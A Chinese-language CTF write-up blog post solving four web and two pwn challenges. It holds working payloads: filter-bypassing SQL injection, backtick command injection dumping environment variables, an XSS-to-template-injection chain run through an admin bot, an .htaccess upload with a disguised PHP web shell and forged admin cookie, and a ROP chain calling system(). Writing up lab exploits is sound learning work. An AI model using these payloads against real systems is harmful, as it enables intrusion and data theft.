---
title: "Week 2 · Web / Pwn"
date: "2026-10-10 20:37:17"
categories:
  - Spark CTF
tags:
  - CTF
  - Writeup
description: "Web 4 题（FLAG 怪盗团·二、大爷模拟器、vibe coding 2、ez_upload）· Pwn 2 题。"
cover: "/img/cover/week2.svg"
---

## Web

### FLAG 怪盗团·二
1. 分析题目
   这是一个sqli问题。题目直接给了php代码，也省得我们判断闭合方式了
   ![](/spark-ctf/images/2026-10-10-20-42-48.png)
   给的信息有过滤词，可双写规避和用其他注释符。显然是单引号闭合
2. 开始注入
   输入
   **'ununionion seselectlect 1,2,3,4#**
   确认显示位
   ![](/spark-ctf/images/2026-10-10-20-47-23.png)
   **'ununionion seselectlect 1,group_concat(table_name),3,4 frfromom infoorrmation_schema.tables where table_schema=database()#**
   获取表名
   ![](/spark-ctf/images/2026-10-10-20-50-58.png)
   获取列名
   **'ununionion seselectlect 1,group_concat(column_name),3,4 frfromom infoorrmation_schema.columns where table_name='flag'#**
   ![](/spark-ctf/images/2026-10-10-20-54-14.png)
   获取字段值
   **'ununionion seselectlect 1,flag,3,4 frfromom flag#**
   ![](/spark-ctf/images/2026-10-10-20-56-44.png)

### 大爷模拟器
1. git
   题目给了文件，还有.git，立刻用git查看提交历史，发现关键数据
   ![](/spark-ctf/images/2026-10-10-21-04-30.png)
2. 分析代码
   首先，waf.php有过滤机制，test.php是核心注入点，flag在环境变量中，open_basedir=/var/www/html:/tmp\
3. 进行注入
   访问**http://0.0.0.0//index.php?page=test&ip=0.0.0.0**
   得到回显，确认可注入
   访问http://0.0.0.0/index.php?page=test&ip=0.0.0.0%60ps%20eww%20-C%20device-agent%20%3E%20/tmp/out.txt%60，将环境变量落入文件中
   访问http://0.0.0.0/index.php?page=test&ip=0.0.0.0`dd%20if=/tmp/out.txt%20bs=1%20skip=1200%20count=120`得到flag（此处需要多次尝试）
   ![](/spark-ctf/images/2026-10-11-09-23-56.png)

### 小雷的 vibe coding 之旅 (2)
1. 查看代码
   可以得知，announcement是全局变量，过滤规则比较宽松，网站还有机器人admin会访问网站，题目提示说是模板问题，直接指向了留言板那里。综合所有信息，能看出来是模板注入来发起XSS攻击
2. 登录并铺垫
   留言板输入

   ```
   <img src=x OnError="fetch('/admin',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'announcement='+encodeURIComponent('{{ cycler.__init__.__globals__.os.popen(&quot;ls /; cat /flag_*&quot;).read() }}')})">
   ```
   从而绕过过滤，并实现注入
3. 获取flag
   只需要等待admin机器人过来查看一下留言板，就可以获取到
   ![](/spark-ctf/images/2026-10-11-12-27-35.png)

### ez_upload
1. 读题
   感觉是最简单的一道，不知为何分值给这么好。题目给了apache，还限制传jpg，一眼看出要上传.htaccess
2. 传.htaccess

   ```bash
   AddType application/x-httpd-php .jpg
   ```
   上面是.htaccess的内容
   再新建jpg，用记事本编辑，输入

   ```php
   GIF89a<script language="php">system($_GET["c"]);</script>
   ```
   然后上传发现需要admin。这个简单，查看一下请求头发现base64编码的guest，换成base64编码的admin即可
3. 拿到flag
   ![](/spark-ctf/images/2026-10-11-12-46-45.png)

## Pwn

### 未公开手稿
1. 反编译
   fmt leak的题，先IDA吧
   ![](/spark-ctf/images/2026-10-12-16-30-34.png)
   作者很贴心地附上了一连串的字符供给我们定位，那直接在命令行nc就可以了
2. 泄露flag
   ![](/spark-ctf/images/2026-10-12-16-38-26.png)
   那一堆c后面取出8个，小端序解码就可以了。得到
   **flag{REDACTED}**

### 宇宙射线·一
1. 读题目加反编译
   显然题目意思时是想让你给pwn文件打一个补丁，然后再运行喂payload。基址也给了，版本也给了，那就可以开始打了
   round写入(0x120f, 0xeb, 'canary')，用来把canary的跳转改成无条件，用的方法是gets读到bss区再调用system()
   build那里写入

   ```Python
    libc = ELF(os.path.join(HERE, 'libc.so.6'))
    bss = libc_base + libc.bss()          
    payload = flat(
        b'A' * 0x58,                     
        b'B' * 8,                        
        b'C' * 8,                         
        libc_base + POP_RDI, bss,
        libc_base + GETS,
        libc_base + POP_RDI, bss,
        libc_base + SYSTEM,
    )
    assert len(payload) <= 240, f'payload too long: {len(payload)}'
    payload = payload.ljust(240, b'X') + b'cat flag\x00'
    return payload
   ```
   用来构造payload，一些gadget的地址也要写在开头譬如
   POP_RDI = 0x10c08d   # pop rdi; ret
   GETS    = 0x87160    # gets()
   SYSTEM  = 0x58750    # system()
2. 运行获取flag
   ![](/spark-ctf/images/2026-10-15-11-26-07.png)
